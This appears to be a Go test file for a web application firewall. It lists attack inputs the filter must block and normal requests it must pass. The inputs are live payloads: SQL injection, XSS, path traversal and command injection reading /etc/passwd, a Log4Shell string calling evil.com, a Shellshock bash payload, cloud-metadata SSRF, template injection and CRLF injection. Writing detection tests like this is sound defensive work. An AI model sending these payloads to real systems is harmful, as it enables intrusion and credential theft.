package waf

import "testing"

func q(s string) Input { return Input{Path: "/search", RawQuery: s, UserAgent: "Mozilla/5.0"} }

func TestAttacksBlocked(t *testing.T) {
	attacks := map[string]Input{
		"union":        q("id=1%20UNION%20SELECT%20username,password%20FROM%20users"),
		"tautology":    q("user=admin'%20OR%20'1'='1"),
		"double-enc":   q("id=1%2527%2520OR%25201%253D1--"),
		"comment-evas": q("id=1/**/UNION/**/SELECT/**/1,2"),
		"sleep":        q("id=1'%20AND%20SLEEP(5)--"),
		"schema":       q("x=select+table_name+from+information_schema.tables"),
		"script":       q("q=<script>alert(1)</script>"),
		"onerror":      q(`q=<img src=x onerror=alert(1)>`),
		"jsuri":        q("next=javascript:alert(document.cookie)"),
		"entity-xss":   q("q=&lt;script&gt;alert(1)&lt;/script&gt;"),
		"traversal":    {Path: "/static/../../../../etc/passwd"},
		"enc-trav":     q("file=..%2f..%2f..%2fetc%2fpasswd"),
		"php-wrapper":  q("page=php://filter/convert.base64-encode/resource=index"),
		"cmd":          q("host=8.8.8.8;cat%20/etc/passwd"),
		"log4shell":    {Path: "/", UserAgent: "${jndi:ldap://evil.com/a}"},
		"shellshock":   {Path: "/cgi", UserAgent: "() { :; }; /bin/bash -c id"},
		"ssrf":         q("url=http://169.254.169.254/latest/meta-data/"),
		"dotenv":       {Path: "/.env"},
		"git":          {Path: "/.git/config"},
		"sqlmap":       {Path: "/", UserAgent: "sqlmap/1.7.2#stable"},
		"body-sqli":    {Path: "/login", Body: []byte("user=admin'--&pass=x"), BodyType: "application/x-www-form-urlencoded"},
		"json-xss":     {Path: "/api/comment", Body: []byte(`{"text":"<svg onload=alert(1)>"}`), BodyType: "application/json"},
		"ssti":         q("name={{7*7}}"),
		"crlf":         q("r=%0d%0aSet-Cookie:%20x=1"),
	}
	for name, in := range attacks {
		res := Inspect(in, nil)
		if res.Score < 5 {
			t.Errorf("%s: score %d (matches %v) — should block", name, res.Score, res.Matches)
		}
	}
}

func TestNormalTrafficPasses(t *testing.T) {
	normal := []Input{
		{Path: "/", UserAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)"},
		{Path: "/products/blue-shirt", RawQuery: "size=m&color=navy&ref=homepage", UserAgent: "Mozilla/5.0"},
		{Path: "/search", RawQuery: "q=what's+the+best+truck+for+towing", UserAgent: "Mozilla/5.0"},
		{Path: "/search", RawQuery: "q=select+a+trailer+from+our+inventory", UserAgent: "Mozilla/5.0"},
		{Path: "/blog/2026/12/how-to-choose-a-union-for-truckers", UserAgent: "Mozilla/5.0"},
		{Path: "/api/orders", Body: []byte(`{"name":"O'Brien","note":"Leave at door; ring bell & wait","qty":2}`), BodyType: "application/json"},
		{Path: "/contact", Body: []byte("name=Jane+Doe&email=jane%40example.com&msg=Hi%2C+I+need+a+quote+for+3+trucks.+Thanks!"), BodyType: "application/x-www-form-urlencoded"},
		{Path: "/wp-content/uploads/2026/logo.png", UserAgent: "Mozilla/5.0"},
		{Path: "/login", Cookie: "session=abc123; theme=dark", UserAgent: "Mozilla/5.0", Headers: []string{"https://www.google.com/"}},
		{Path: "/search", RawQuery: "q=1%3D1+math+homework", UserAgent: "Mozilla/5.0"},
		{Path: "/upload", Body: []byte("\x89PNG<script>"), BodyType: "image/png"},
	}
	for _, in := range normal {
		if res := Inspect(in, nil); res.Score >= 5 {
			t.Errorf("false positive on %+v: %v", in, res.Matches)
		}
	}
}

func TestDisabledRule(t *testing.T) {
	in := Input{Path: "/.env"}
	if Inspect(in, func(id string) bool { return id == "scan-001" }).Score != 0 {
		t.Fatal("disabled rule still matched")
	}
}
